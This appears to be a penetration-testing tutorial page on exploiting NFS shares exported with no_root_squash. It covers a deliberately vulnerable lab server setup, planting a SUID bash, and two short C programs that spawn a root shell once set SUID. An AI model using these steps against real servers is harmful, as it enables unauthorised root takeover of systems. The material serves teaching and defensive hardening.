# NFS Root Squashing

NFS (Network File System) allows remote systems to mount shared directories as if they were local. However, Root Squashing is a security feature that prevents the root user on a client machine from having root privileges on the NFS server. When `no_root_squash` is enabled, this restriction is removed, creating a privilege escalation risk.

## What is Root Squashing?

- Root squashing maps requests from the root user (UID 0) on NFS clients to the anonymous user (often `nobody`) on the server.
- This restriction prevents root on a client from having unrestricted access to files on the server.


### Vulnerable Configuration Example

```bash
/data/ 192.168.1.0/24(rw,sync,no_root_squash,no_all_squash)
```

- Using `no_root_squash` grants root users on any client in the subnet full root access to the NFS share.
- Dangerous because root privileges on the client are preserved on the server-side, allowing malicious actions.

## Setting Up an NFS Server (Vulnerable Configuration)

1. Install NFS Server Packages

```bash
yum install nfs*
```

2. Check SELinux & Create a Shared Directory

```bash
sestatus
```

```bash
mkdir /data
```

```bash
chmod -R 777 /data
```

3. Configure NFS Exports

```bash
vim /etc/exports
```

- Add the following entry:

```bash
/data/ 192.168.1.0/24(rw,sync,no_root_squash,no_all_squash)
```

> This grants all clients in the 192.168.1.0/24 subnet full root access to `/data`.


4. Restart NFS Services

```bash
systemctl restart nfs-server.service
systemctl restart nfs-mountd.service
systemctl restart nfs-utils.service
systemctl restart rpcbind.service
```

## Exploiting the Misconfiguration

- Identify Shared Directories

```bash
showmount -e 192.168.1.32
```

- Mount the Share

```bash
mount -t nfs 192.168.1.35:/data /mnt
```

- Exploit the Weak Permissions

> Since `no_root_squash` is enabled, root users on the client can create and modify files as root.


### Create a SUID Shell

```bash
cp -v /usr/bin/bash /data
```

```bash
chown root:root bash
```

```bash
chmod +s bash
```

### Now execute:

```bash
./mnt/bash -p
```

```bash
./bash -p
```

## Compiling a Privilege Escalation Binary

- Create a C program that spawns a root shell.

### Method 1: Using setuid(0)

```bash
vim /mnt/rootme.c
```

```c
#include <stdio.h>  
#include <stdlib.h>  
#include <unistd.h>  
  
int main() {
    setgid(0);  
    setuid(0);  
    system("/bin/bash");  
    return 0;  
}
```

- Save this as `/mnt/rootme.c`, then compile:

```bash
gcc /mnt/rootme.c -o /mnt/rootme
```

```bash
chmod +s /mnt/rootme
```

- Execute:

```bash
/mnt/rootme
```

```bash
id
```


### Method 2: Using setresuid(0,0,0)

```bash
vim /mnt/rootme2.c
```

```c
#include <stdio.h>  
#include <stdlib.h>  
#include <unistd.h>  
  
int main(void) {  
    setresuid(0, 0, 0);  
    system("/bin/sh");  
}
```

- Compile and set permissions:

```bash
gcc /mnt/rootme2.c -o /mnt/rootme2
```

```bash
chmod +s /mnt/rootme2
```

- Execute:

```bash
/mnt/rootme2
```

```bash
id
```


## Alternate Example Steps

```bash
mkdir /tmp/nfsdir
```

```bash
mount -t nfs 192.168.1.206:/tmp /tmp/nfsdir
```

```bash
cd /tmp/nfsdir
```

 - copy desired shell

```bash
cp /bin/bash .
```

- set SUID permission

```bash
chmod +s bash
```


## NFS Export Option Comparison

| Export Option | Root on Client = Root on Server? | Security Risk |
| :-- | :-- | :-- |
| `root_squash` | No | Low |
| `no_root_squash` | Yes | Critical |



**Key Point:**
Never use `no_root_squash` in production or shared environments—doing so can lead to full server root compromise through simple file operations by attackers.


## Example Sudoers Configuration

```bash
# Cmnd alias specification

Cmnd_Alias MOUNT_CMDS =/usr/bin/mount, /usr/sbin/showmount

# User privilege specification

root    ALL=(ALL:ALL) ALL
armour  ALL=(ALL:ALL) MOUNT_CMDS
```

## Related
- [Finding and Reviewing SUID SGID](Permissions-in-Linux/Finding-and-Reviewing-SUID-SGID.md) — exploit plants SUID-root binary
- [Exploiting Shared Library Misconfigurations](Permissions-in-Linux/SUID-Privilege-Escalation/Exploiting-Shared-Library-Misconfigurations.md) — related SUID escalation
- [Linux Applications and Services Enumeration](Linux-Applications-and-Services-Enumeration.md) — discover NFS exports
- [Linux Privilege Escalation](README.md) — parent privesc overview
